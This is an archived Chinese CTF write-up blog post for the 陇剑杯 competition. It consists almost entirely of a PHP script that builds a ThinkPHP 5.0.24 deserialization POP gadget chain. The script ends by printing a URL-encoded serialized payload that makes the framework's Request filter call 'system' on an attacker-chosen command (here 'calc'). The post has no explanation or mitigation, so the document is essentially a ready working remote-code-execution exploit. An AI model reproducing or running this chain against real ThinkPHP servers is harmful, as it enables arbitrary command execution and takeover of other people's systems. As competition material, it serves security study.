---
title: 陇剑杯WP→
author: kveln
blog_name: guokeya.github.io
blog_url: https://guokeya.github.io/
source_url: https://guokeya.github.io/post/4ESkrhY6R
published_at: '2021-09-28'
archived_at: '2027-01-02'
category: 10-ctf-writeups
tags:
- CTF
- Web安全
summary: tp5.0.24 RCE POP
license: 版权归原作者所有
content_hash: sha256:1d11c023e4720b36e1139346fdd073bdbef7e5a8bb059a66119f34cea93bf467
---

> **原文标题**：陇剑杯WP→
> **作者 / 博客**：kveln（[guokeya.github.io](https://guokeya.github.io/)）
> **原文链接**：<https://guokeya.github.io/post/4ESkrhY6R>
> **发布日期**：2021-09-28 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

```
<?php

namespace think\process\pipes {
    class Windows
    {
        private $files = [];

        public function __construct()
        {
            $this->files = [new \think\model\Merge];
        }
    }
}

namespace think\model {

    use think\Model;

    class Merge extends Model
    {
        protected $append = [];
        protected $error;

        public function __construct()
        {
            $this->append = [
                'bb' => 'getError'
            ];
            $this->error = (new \think\model\relation\BelongsTo);
        }
    }
}

namespace think {
    class Model
    {
    }

    class Request
    {
        protected $get     = ["<removeWhereField><"=>"calc"];
        protected $filter = ["system"] ;
    }
}

namespace think\console {
    class Output
    {
        protected $styles = [];
        private $handle = null;

        public function __construct()
        {
            $this->styles = ['removeWhereField'];
            $this->handle = (new \think\session\driver\Memcache(new \think\cache\driver\Memcache(new \think\Request)));
        }
    }
}

namespace think\model\relation {
    class BelongsTo
    {
        protected $query;

        public function __construct()
        {
            $this->query = (new \think\console\Output);
        }
    }
}

namespace think\session\driver {
    class Memcache
    {
        protected $handler;

        public function __construct($handler)
        {
            $this->handler = $handler;
        }
    }
}

namespace think\cache\driver {
    class Memcache
    {
        protected $tag = true;
        protected $handler;

        public function __construct($handler)
        {
            $this->handler = $handler;
        }
    }
}

namespace {
    echo urlencode(serialize(new \think\process\pipes\Windows));
}
```

下一篇：
[陇剑杯WP→](https://guokeya.github.io/post/0LQXJC3RD/)

Copyright ©
[Powered by Gridea](https://github.com/getgridea/gridea)

[▲](#)
